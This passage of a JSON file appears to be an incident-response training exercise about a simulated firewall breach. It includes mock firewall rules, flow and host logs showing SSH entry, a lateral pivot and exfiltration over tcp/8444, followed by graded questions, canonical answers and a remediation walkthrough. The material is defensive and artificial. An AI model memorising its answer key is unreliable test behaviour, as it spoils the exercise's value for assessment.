        "content": "{\n  \"egressRules\": [\n    {\n      \"priority\": 1,\n      \"name\": \"ALLOW_PROXY_ONLY\",\n      \"from\": \"internal\",\n      \"to\": \"untrust\",\n      \"source\": \"10.80.2.10/32\",\n      \"service\": \"tcp/80,tcp/443\",\n      \"action\": \"allow\"\n    },\n    {\n      \"priority\": 2,\n      \"name\": \"DR_BACKUP_SYNC_BYPASS\",\n      \"from\": \"any\",\n      \"to\": \"untrust\",\n      \"source\": \"172.28.0.0/16\",\n      \"destination\": \"any\",\n      \"service\": \"tcp/8444\",\n      \"action\": \"allow\"\n    },\n    {\n      \"priority\": 3,\n      \"name\": \"DENY_DIRECT_EGRESS\",\n      \"from\": \"any\",\n      \"to\": \"untrust\",\n      \"source\": \"any\",\n      \"service\": \"any\",\n      \"action\": \"deny\"\n    }\n  ]\n}"
      },
      {
        "id": "ev-6",
        "label": "NetFlow Egress & Squid Proxy Logs",
        "category": "Network Flow Log",
        "formatHint": "syslog",
        "sourceDevice": "fw-edge-pan",
        "timezone": "UTC",
        "content": "2026-12-12T01:28:04Z FLOW OUT rule=DR_BACKUP_SYNC_BYPASS src=172.28.4.12:58012 dst=198.51.100.73:8444 proto=tcp bytes=912480112\n2026-12-12T01:28:04Z PROXY squid-01: 0 requests logged for destination 198.51.100.73"
      },
      {
        "id": "ev-7",
        "label": "Host Audit — sftp-dmz-01 & jump-mgmt-01",
        "category": "Host Telemetry",
        "formatHint": "syslog",
        "sourceDevice": "siem-01",
        "timezone": "UTC",
        "content": "2026-12-12T01:13:02Z sftp-dmz-01 sshd-legacy[4412]: Accepted publickey for admin_stage on port 2222 from 198.51.100.73\n2026-12-12T01:19:45Z jump-mgmt-01 (172.28.9.20) sshd[891]: Accepted session from 172.28.4.12 using cached key\n2026-12-12T01:23:10Z erp-db-01 oracle: Bulk export 904 MB initiated by session from 172.28.9.20 -> staged back to 172.28.4.12"
      },
      {
        "id": "ev-8",
        "label": "CMDB Baseline Security Requirements",
        "category": "Architecture Standard",
        "formatHint": "text",
        "sourceDevice": "cmdb-prod",
        "content": "1. Only partner 203.0.113.10/32 is authorized to access 172.28.4.12 on tcp/22 (port 2222 legacy admin must be closed).\n2. dmz-app (level 50) must NEVER communicate directly with dmz-mgmt (level 50).\n3. All outbound transfers on tcp/8444 belong solely to DR host 172.28.9.50 -> DR Vault 192.0.2.200."
      }
    ],
    "topology": {
      "summary": "Multi-tier topology linking External clients, Edge PAN-OS, DMZ App & DMZ Mgmt segments, Core ASA, and Internal ERP.",
      "nodes": [
        {
          "id": "ext_b2b",
          "label": "Authorized Partner",
          "type": "cloud",
          "ipOrCidr": "203.0.113.10",
          "zone": "untrust",
          "evidenceIds": [
            "ev-1",
            "ev-3",
            "ev-8"
          ]
        },
        {
          "id": "ext_unk",
          "label": "External Host 198.51.100.73",
          "type": "cloud",
          "ipOrCidr": "198.51.100.73",
          "zone": "untrust",
          "evidenceIds": [
            "ev-3",
            "ev-6",
            "ev-7"
          ]
        },
        {
          "id": "pan",
          "label": "fw-edge-pan",
          "type": "firewall",
          "ipOrCidr": "172.28.0.1",
          "zone": "Edge",
          "role": "PAN-OS Perimeter",
          "evidenceIds": [
            "ev-1",
            "ev-3",
            "ev-5",
            "ev-6"
          ]
        },
        {
          "id": "sftp",
          "label": "sftp-dmz-01",
          "type": "server",
          "ipOrCidr": "172.28.4.12",
          "zone": "dmz-app (lvl 50)",
          "evidenceIds": [
            "ev-1",
            "ev-3",
            "ev-4",
            "ev-6",
            "ev-7"
          ]
        },
        {
          "id": "jump",
          "label": "jump-mgmt-01",
          "type": "server",
          "ipOrCidr": "172.28.9.20",
          "zone": "dmz-mgmt (lvl 50)",
          "evidenceIds": [
            "ev-4",
            "ev-7"
          ]
        },
        {
          "id": "asa",
          "label": "fw-core-asa",
          "type": "firewall",
          "ipOrCidr": "172.28.4.1",
          "zone": "Core",
          "role": "Cisco ASA 50/100",
          "evidenceIds": [
            "ev-2",
            "ev-4"
          ]
        },
        {
          "id": "erp",
          "label": "erp-db-01",
          "type": "server",
          "ipOrCidr": "10.80.12.44",
          "zone": "internal-erp (lvl 100)",
          "evidenceIds": [
            "ev-2",
            "ev-4",
            "ev-7"
          ]
        }
      ],
      "links": [
        {
          "from": "ext_b2b",
          "to": "pan",
          "label": "SFTP Partner",
          "protocol": "TCP/22"
        },
        {
          "from": "ext_unk",
          "to": "pan",
          "label": "Ingress/Egress",
          "protocol": "TCP/2222,8444"
        },
        {
          "from": "pan",
          "to": "sftp",
          "label": "dmz-app",
          "protocol": "TCP/22,2222"
        },
        {
          "from": "sftp",
          "to": "asa",
          "label": "Gi0/1 (lvl 50)",
          "protocol": "TCP/22"
        },
        {
          "from": "asa",
          "to": "jump",
          "label": "Gi0/2 (lvl 50)",
          "protocol": "TCP/22"
        },
        {
          "from": "jump",
          "to": "asa",
          "label": "Gi0/2 -> Gi0/3",
          "protocol": "TCP/1521"
        },
        {
          "from": "asa",
          "to": "erp",
          "label": "internal-erp (lvl 100)",
          "protocol": "TCP/1521"
        }
      ]
    },
    "hints": [
      "Stage 1 (Entry): Inspect OBJ-PARTNER-TEMP in ev-1 and correlate it against the allowed port 2222 sessions in ev-3 and ev-7.",
      "Stage 2 (Pivot): On Cisco ASA (ev-2), dmz-app and dmz-mgmt share security-level 50 with NO inbound ACL on dmz-app; \"same-security-traffic permit inter-interface\" enabled the pivot to 172.28.9.20 and onward to ERP port 1521.",
      "Stage 3 (Exfiltration): Check ev-5 + ev-6 showing DR_BACKUP_SYNC_BYPASS allowed 172.28.0.0/16 -> any on tcp/8444 directly past the proxy."
    ],
    "investigationFields": [
      {
        "id": "stale_object_cidr",
        "label": "Stale CIDR Left in OBJ-PARTNER-TEMP",
        "prompt": "Which decommissioned CIDR block inside OBJ-PARTNER-TEMP allowed initial external SSH entry?",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "cidr-198-51-100-0-24",
            "label": "198.51.100.0/24"
          },
          {
            "id": "cidr-203-0-113-10-32",
            "label": "203.0.113.10/32"
          },
          {
            "id": "cidr-172-28-4-0-24",
            "label": "172.28.4.0/24"
          },
          {
            "id": "cidr-192-0-2-200-32",
            "label": "192.0.2.200/32"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "asa_pivot_setting",
        "label": "Cisco ASA Setting Enabling DMZ-to-DMZ Pivot",
        "prompt": "Identify the Cisco ASA configuration directive that permitted dmz-app (lvl 50) to reach dmz-mgmt (lvl 50).",
        "type": "single_select",
        "weight": 20,
        "required": true,
        "options": [
          {
            "id": "cmd-same-sec-inter",
            "label": "same-security-traffic permit inter-interface"
          },
          {
            "id": "cmd-same-sec-intra",
            "label": "same-security-traffic permit intra-interface"
          },
          {
            "id": "cmd-nat-control",
            "label": "nat-control"
          },
          {
            "id": "cmd-inspect-icmp",
            "label": "inspect icmp"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "exfil_port",
        "label": "Direct Egress Exfiltration Protocol & Port",
        "prompt": "Which protocol and port carried the 912 MB proxy-bypassing exfiltration?",
        "type": "single_select",
        "weight": 15,
        "required": true,
        "options": [
          {
            "id": "port-tcp-8444",
            "label": "tcp/8444"
          },
          {
            "id": "port-tcp-2222",
            "label": "tcp/2222"
          },
          {
            "id": "port-tcp-22",
            "label": "tcp/22"
          },
          {
            "id": "port-udp-123",
            "label": "udp/123"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "attacker_ip",
        "label": "External Threat Actor IP",
        "prompt": "Select the external IP that both logged into port 2222 and received the 8444 exfiltration.",
        "type": "single_select",
        "weight": 15,
        "required": true,
        "options": [
          {
            "id": "att-198-51-100-73",
            "label": "198.51.100.73"
          },
          {
            "id": "att-203-0-113-10",
            "label": "203.0.113.10"
          },
          {
            "id": "att-192-0-2-99",
            "label": "192.0.2.99"
          },
          {
            "id": "att-172-28-4-12",
            "label": "172.28.4.12"
          }
        ],
        "expectedSelectionCount": 1
      },
      {
        "id": "remediation_plan",
        "label": "Comprehensive Non-Disruptive Remediation Plan",
        "prompt": "Select all required firewall changes that stop the breach while keeping B2B partner 203.0.113.10 and DR Vault 192.0.2.200 online.",
        "type": "multi_select",
        "weight": 30,
        "required": true,
        "options": [
          {
            "id": "prune_obj_and_2222",
            "label": "Remove the unauthorized external IP from OBJ-PARTNER-TEMP and remove tcp/2222 from ALLOW_PARTNER_SFTP_ADMIN"
          },
          {
            "id": "disable_asa_same_sec",
            "label": "Disable inter-interface same-security-level traffic forwarding on the ASA and apply explicit ACLs on dmz-app"
          },
          {
            "id": "scope_dr_egress",
            "label": "Restrict DR_BACKUP_SYNC_BYPASS to src=172.28.9.50/32 -> dst=192.0.2.200/32 on the required backup port"
          },
          {
            "id": "block_partner_22",
            "label": "Block 203.0.113.10/32 on tcp/22 to freeze all EDI traffic"
          },
          {
            "id": "block_ntp_noise",
            "label": "Focus remediation only on 192.0.2.99 UDP/123 probes"
          }
        ],
        "expectedSelectionCount": 3
      }
    ],
    "gradingRules": [
      {
        "fieldId": "stale_object_cidr",
        "canonicalAnswer": "cidr-198-51-100-0-24",
        "optionExplanations": {
          "cidr-198-51-100-0-24": "The CMDB baseline and `fw-edge-pan` object-group config show stale vendor range `198.51.100.0/24` remained inside `OBJ-PARTNER-TEMP`, admitting `198.51.100.73`.",
          "cidr-203-0-113-10-32": "`203.0.113.10/32` is the active B2B EDI partner that must remain allowed on TCP/22.",
          "cidr-172-28-4-0-24": "`172.28.4.0/24` is the internal `dmz-app` subnet, not an external partner CIDR.",
          "cidr-192-0-2-200-32": "`192.0.2.200/32` is the authorized DR Backup Vault destination."
        },
        "missedGuidance": "Inspect OBJ-PARTNER-TEMP in ev-1 against CMDB standard in ev-8."
      },
      {
        "fieldId": "asa_pivot_setting",
        "canonicalAnswer": "cmd-same-sec-inter",
        "optionExplanations": {
          "cmd-same-sec-inter": "`same-security-traffic permit inter-interface` overrides the ASA default block between interfaces sharing security-level 50 (`dmz-app` and `dmz-mgmt`).",
          "cmd-same-sec-intra": "`intra-interface` allows hairpinning out the same interface, not crossing between two distinct security-level-50 interfaces.",
          "cmd-nat-control": "`nat-control` governs NAT requirements rather than same-security-level inter-interface routing.",
          "cmd-inspect-icmp": "`inspect icmp` tracks stateful ICMP echo replies and does not allow lateral SSH/SMB between DMZ interfaces."
        },
        "missedGuidance": "Review Cisco ASA security-level 50 rules in ev-2 to see what allowed cross-interface level-50 flows."
      },
      {
        "fieldId": "exfil_port",
        "canonicalAnswer": "port-tcp-8444",
        "optionExplanations": {
          "port-tcp-8444": "NetFlow egress telemetry and `DR_BACKUP_SYNC_BYPASS` logs confirm 912 MB left directly to `198.51.100.73` over `tcp/8444`, bypassing the Squid proxy.",
          "port-tcp-2222": "`tcp/2222` was the legacy inbound admin SSH port used for initial access into `sftp-dmz-01`, not the 912 MB egress channel.",
          "port-tcp-22": "`tcp/22` is the standard partner SFTP port for `203.0.113.10`.",
          "port-udp-123": "`udp/123` reflects unrelated background NTP probes from `192.0.2.99`."
        },
        "missedGuidance": "Check ev-5 and ev-6 for the direct egress port bypassing Squid."
      },
      {
        "fieldId": "attacker_ip",
        "canonicalAnswer": "att-198-51-100-73",
        "optionExplanations": {
          "att-198-51-100-73": "Ingress logs and egress NetFlow correlate `198.51.100.73` as both the SSH port-2222 intruder and the TCP/8444 exfiltration sink.",
          "att-203-0-113-10": "`203.0.113.10` is the legitimate B2B EDI partner.",
          "att-192-0-2-99": "`192.0.2.99` only sent unrelated blocked/noisy UDP/123 NTP probes.",
          "att-172-28-4-12": "`172.28.4.12` is the internal DMZ host `sftp-dmz-01`, not an external IP."
        },
        "missedGuidance": "Identify the source/destination IP matching both ev-3/ev-7 port 2222 and ev-6 egress 8444 (ignore benign NTP 192.0.2.99)."
      },
      {
        "fieldId": "remediation_plan",
        "canonicalAnswer": [
          "prune_obj_and_2222",
          "disable_asa_same_sec",
          "scope_dr_egress"
        ],
        "optionExplanations": {
          "prune_obj_and_2222": "Removing `198.51.100.0/24` and legacy port `tcp/2222` closes initial ingress while keeping `203.0.113.10:22` intact.",
          "disable_asa_same_sec": "Removing `same-security-traffic permit inter-interface` and applying explicit `dmz-app` ACLs prevents DMZ-to-DMZ lateral movement.",
          "scope_dr_egress": "Tightening `DR_BACKUP_SYNC_BYPASS` to the backup server and DR vault `192.0.2.200/32` blocks arbitrary TCP/8444 exfiltration.",
          "block_partner_22": "Blocking `203.0.113.10` causes an outage for legitimate B2B EDI traffic.",
          "block_ntp_noise": "Focusing on `192.0.2.99` NTP noise leaves all three breach paths wide open."
        },
        "missedGuidance": "Fix all 3 firewall stages without blocking legitimate partner 203.0.113.10 or DR Vault 192.0.2.200."
      }
    ],
    "solution": {
      "canonicalAnswersByField": {
        "stale_object_cidr": "cidr-198-51-100-0-24",
        "asa_pivot_setting": "cmd-same-sec-inter",
        "exfil_port": "port-tcp-8444",
        "attacker_ip": "att-198-51-100-73",
        "remediation_plan": [
          "prune_obj_and_2222",
          "disable_asa_same_sec",
          "scope_dr_egress"
        ]
      },
      "incidentSummary": "Threat actor 198.51.100.73 exploited stale object-group 198.51.100.0/24 on legacy SSH port 2222, pivoted across equal-security-level ASA DMZ zones via `same-security-traffic permit inter-interface` to extract 904 MB from ERP DB, and exfiltrated via an unscoped tcp/8444 DR rule.",
      "rootCause": "Three compounding policy failures: (1) stale vendor prefix in OBJ-PARTNER-TEMP and legacy admin port 2222 left open on fw-edge-pan; (2) Cisco ASA `same-security-traffic permit inter-interface` without an inbound ACL on dmz-app allowed sftp-dmz-01 to SSH into jump-mgmt-01 and reach ERP port 1521; (3) DR_BACKUP_SYNC_BYPASS lacked source/destination scoping, letting sftp-dmz-01 bypass Squid on tcp/8444.",
      "supportingEvidence": [
        {
          "artifactId": "ev-1",
          "artifactLabel": "fw-edge-pan Object-Group & Ingress Policy",
          "finding": "OBJ-PARTNER-TEMP still contains decommissioned 198.51.100.0/24 and permits tcp/2222.",
          "supportsConclusion": "Enabled initial access by 198.51.100.73."
        },
        {
          "artifactId": "ev-2",
          "artifactLabel": "fw-core-asa Configuration",
          "finding": "same-security-traffic permit inter-interface enabled between level-50 interfaces dmz-app and dmz-mgmt with no inbound ACL on dmz-app.",
          "supportsConclusion": "Enabled lateral pivot from sftp-dmz-01 to jump-mgmt-01."
        },
        {
          "artifactId": "ev-5",
          "artifactLabel": "fw-edge-pan Egress Rules",
          "finding": "DR_BACKUP_SYNC_BYPASS allows entire 172.28.0.0/16 to destination any on tcp/8444.",
          "supportsConclusion": "Enabled 912 MB proxy bypass exfiltration."
        }
      ],
      "stepByStepWalkthrough": [
        "Rule out 192.0.2.99 UDP/123 in ev-3 (denied harmless NTP noise).",
        "Trace 198.51.100.73 entering sftp-dmz-01:2222 (ev-3, ev-7) through stale CIDR 198.51.100.0/24 (ev-1).",
        "Trace the ASA pivot (ev-4) across level-50 zones allowed by same-security-traffic permit inter-interface (ev-2), then hitting ERP 10.80.12.44:1521 via jump-mgmt-01.",
        "Trace egress staging from sftp-dmz-01 to 198.51.100.73:8444 matching DR_BACKUP_SYNC_BYPASS (ev-5, ev-6)."
      ],
      "containmentSteps": [
        "Block 198.51.100.73 at fw-edge-pan and clear active ASA xlate/conn entries.",
        "Isolate sftp-dmz-01 and jump-mgmt-01; revoke admin_stage keys and DB credentials."
      ],
      "remediationSteps": [
        "Remove 198.51.100.0/24 and port 2222 while preserving 203.0.113.10/32 on tcp/22.",
        "Issue `no same-security-traffic permit inter-interface` on fw-core-asa and bind strict inbound ACLs on dmz-app.",
        "Tighten DR_BACKUP_SYNC_BYPASS strictly to 172.28.9.50/32 -> 192.0.2.200/32 on tcp/8444."
      ],
      "verificationSteps": [
        "Confirm partner 203.0.113.10 SFTP uploads and DR sync from 172.28.9.50 -> 192.0.2.200 continue cleanly.",
        "Verify sftp-dmz-01 cannot initiate SSH to dmz-mgmt or direct outbound tcp/8444."
      ],
      "keyTakeaways": [
        "Object-group sprawl silently survives rule audits unless group members are reconciled against CMDB.",
        "Cisco ASA inter-interface same-security-traffic removes implicit level separation unless paired with explicit interface ACLs."
      ],
      "mitreTechniques": [
        "T1133 - External Remote Services",
        "T1021.004 - SSH Lateral Movement",
        "T1048 - Exfiltration Over Alternative Protocol"
      ],
      "references": [
        {
          "title": "NIST SP 800-41 Rev. 1 — Multi-Layer Firewall Architecture",
          "identifier": "NIST-800-41r1"
        },
        {
          "title": "Cisco ASA Security Level & Same-Security-Traffic Reference",
          "identifier": "CISCO-ASA-SECLVL"
        }
      ]
    },
    "contentVersion": "3.0"
  }
];
